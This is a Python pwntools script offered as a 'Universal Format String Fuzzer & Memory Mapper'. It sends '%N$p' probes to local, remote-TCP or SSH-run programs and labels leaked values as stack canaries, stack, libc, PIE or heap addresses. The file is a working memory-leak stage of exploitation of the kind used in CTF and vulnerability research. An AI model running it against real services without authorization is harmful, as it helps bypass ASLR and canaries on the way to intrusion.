#!/usr/bin/env python3
import argparse
import re
from pwn import *
from pwnlib.term import text

# Keep pwntools logging quiet so our fuzzing table is easy to read
context.log_level = 'error'

def parse_args():
    parser = argparse.ArgumentParser(description="Universal Format String Fuzzer & Memory Mapper")
    parser.add_argument("binary", nargs="?", help="Path to the local ELF binary")
    parser.add_argument("--blind", action="store_true", help="Fuzz blindly without a local binary")
    parser.add_argument("--arch", type=str, default="amd64", choices=["amd64", "i386"], help="Architecture for blind fuzzing (default: amd64)")
    parser.add_argument("-n", "--num", type=int, default=40, help="Number of indices to fuzz (default: 40)")
    parser.add_argument("--host", type=str, help="Optional: Remote server IP")
    parser.add_argument("--port", type=int, help="Optional: Remote server Port")
    parser.add_argument("--user", type=str, help="Optional: SSH Username")
    parser.add_argument("--passwd", type=str, help="Optional: SSH Password")
    parser.add_argument("--rpath", type=str, help="Optional: Remote binary path if different from local (e.g. /home/user2/file)")
    parser.add_argument("--prompt", type=str, help="Optional: Text to wait for before sending payload (e.g., 'Enter:')")
    parser.add_argument("--sequence", type=str,
        help=(
            "Comma-separated interaction sequence. "
            "Use FUZZ to mark where the format-string probe is injected. "
            "Every other entry is a REQUIRED literal input the program needs "
            "to keep running (e.g. a menu choice). "
            "Example: '1,FUZZ,1234' sends '1', then the probe, then '1234'. "
            "Anything that isn't FUZZ is sent exactly as typed."
        )
    )
    
    args = parser.parse_args()
    if not args.binary and not args.blind:
        parser.error("the following arguments are required: binary (or specify --blind)")
    if args.blind and (not args.host or not args.port):
        parser.error("--blind requires both --host and --port")
    return args

def identify_pointer(i, leaked_hex):
    try:
        leaked_int = int(leaked_hex, 16)
    except ValueError:
        return f"[-] Index %{i:02d}$p : {leaked_hex}  (Invalid Hex)"
        
    arch = context.arch

    # 1. INPUT OFFSET (Did we read our own 'AAAAAAAA' or 'AAAA' padding?)
    if arch == 'amd64' and leaked_int == 0x4141414141414141:
        return text.green(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- INPUT OFFSET (User Data)")
    elif arch == 'i386' and (leaked_int == 0x41414141):
        return text.green(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- INPUT OFFSET (User Data)")

    # 2. STACK CANARY (Must end in '00' AND be high entropy)
    if arch == 'amd64':
        if (leaked_int & 0xFF) == 0x00 and leaked_int > 0xffffffffffffff:
            return text.yellow(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- STACK CANARY")
    elif arch == 'i386':
        if (leaked_int & 0xFF) == 0x00 and leaked_int > 0xf0000000: # Heuristic for 32-bit canary
            return text.yellow(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- STACK CANARY")

    # 3. STACK ADDRESSES
    if arch == 'amd64':
        if 0x7ff000000000 <= leaked_int <= 0x7fffffffffff:
            return text.cyan(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- STACK ADDRESS")
    else: # i386
        if 0xff000000 <= leaked_int <= 0xffffffff:
            return text.cyan(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- STACK ADDRESS")

    # 4. LIBC / SHARED LIBRARIES
    if arch == 'amd64':
        if 0x700000000000 <= leaked_int < 0x7ff000000000:
            return text.magenta(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- LIBC / LIB")
    else: # i386
        if 0xf7000000 <= leaked_int <= 0xf7ffffff:
            return text.magenta(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- LIBC / LIB")

    # 5. PIE / CODE SECTION
    if arch == 'amd64':
        if 0x550000000000 <= leaked_int <= 0x56ffffffffff:
            return text.blue(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- PIE (CODE BASE)")
    else: # i386
        if 0x08048000 <= leaked_int <= 0x08ffffff:
            return text.blue(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- PIE (CODE BASE)")

    # 6. HEAP
    if arch == 'amd64':
        if 0x570000000000 <= leaked_int <= 0x5fffffffffff:
            return text.red(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- HEAP")
    else: # i386
        if 0x09000000 <= leaked_int <= 0x0affffff:
            return text.red(f"[+] Index %{i:02d}$p : {leaked_hex}  <-- HEAP")

    # 7. LOW VALUES / NULL
    if leaked_int == 0:
        return f"[-] Index %{i:02d}$p : (nil)      <-- NULL"
    
    else:
        try:
            # Attempt to decode as Little Endian ASCII
            raw_bytes = p64(leaked_int) if arch == 'amd64' else p32(leaked_int)
            # Only keep printable characters (ignore nulls and unprintables)
            ascii_str = "".join(chr(b) if 32 <= b <= 126 else "." for b in raw_bytes)
            
            # If it's not entirely unprintable dots, display it!
            if ascii_str.strip(".") != "":
                return f"[-] Index %{i:02d}$p : {leaked_hex}  (Unknown) -> ASCII: '{ascii_str}'"
        except:
            pass
            
        return f"[-] Index %{i:02d}$p : {leaked_hex}  (Unknown Data/Constant)"

def main():
    args = parse_args()
    
    # Load binary context
    if args.binary:
        elf = context.binary = ELF(args.binary, checksec=False)
        print(f"[*] Starting Auto-Fuzzer on {args.binary}")
    else:
        context.arch = args.arch
        print(f"[*] Starting Blind Auto-Fuzzer on {args.host}:{args.port}")
    
    print(f"[*] Fuzzing first {args.num} indices...\n")

    # Establish remote connection if provided
    ssh_conn = None
    if args.host and args.user:
        print(f"[*] Connecting to {args.host} via SSH...")
        ssh_conn = ssh(user=args.user, host=args.host, port=args.port or 22, password=args.passwd)
        print("[+] Connected!\n")

    # Prepare interaction sequence
    if args.sequence:
        steps = [s.strip() for s in args.sequence.split(',')]
    else:
        steps = ["FUZZ"]

    for i in range(1, args.num + 1):
        try:
            # 1. Connect
            if ssh_conn:
                remote_target = args.rpath if args.rpath else args.binary
                p = ssh_conn.process(remote_target)
            elif args.host and not args.user:
                p = remote(args.host, args.port)
            else:
                p = process(args.binary)

            # Accumulate all output
            all_output = b""
            
            # Execute interaction sequence
            # Each step is either:
            #   FUZZ  -> inject the format-string probe for index i
            #   <anything else>  -> a required literal input the program
            #                       needs before it reaches the vuln point
            for step_idx, step in enumerate(steps):
                # Wait for prompt if specified
                if args.prompt:
                    try:
                        all_output += p.recvuntil(args.prompt.encode(), timeout=1)
                    except:
                        pass
                else:
                    # Give the program a moment to print its prompt even
                    # without an explicit --prompt anchor
                    try:
                        all_output += p.recvrepeat(0.15)
                    except:
                        pass

                if step.upper() == "FUZZ":
                    payload = f'AAAAAAAA.%{i}$p'.encode()
                    p.sendline(payload)
                else:
                    # Literal required input — send it so the program keeps running
                    p.sendline(step.encode())
            
            # Capture final output
            all_output += p.recvrepeat(0.5)
            resp = all_output.decode(errors='ignore')
            
            # Extract Hex Pointer
            # Look for 0x... after the AAAAAAAA
            match = re.search(r'AAAAAAAA\.0x[0-9a-f]+', resp)
            if not match:
                # Fallback to any hex pointer if AAAAAAAA wasn't found (e.g. different padding)
                match = re.search(r'0x[0-9a-f]+', resp)

            if match:
                ptr = match.group(0)
                if 'AAAAAAAA.' in ptr:
                    ptr = ptr.split('AAAAAAAA.')[1]
                print(identify_pointer(i, ptr))
            else:
                print(f"[-] Index %{i:02d}$p : No pointer leaked")

            p.close()

        except EOFError:
            print(f"[!] Target crashed or closed connection on index {i}")
        except Exception as e:
            print(f"[!] Error on index {i}: {e}")

    if ssh_conn:
        ssh_conn.close()
        
    print("\n[*] Fuzzing complete!")

if __name__ == "__main__":
    main()
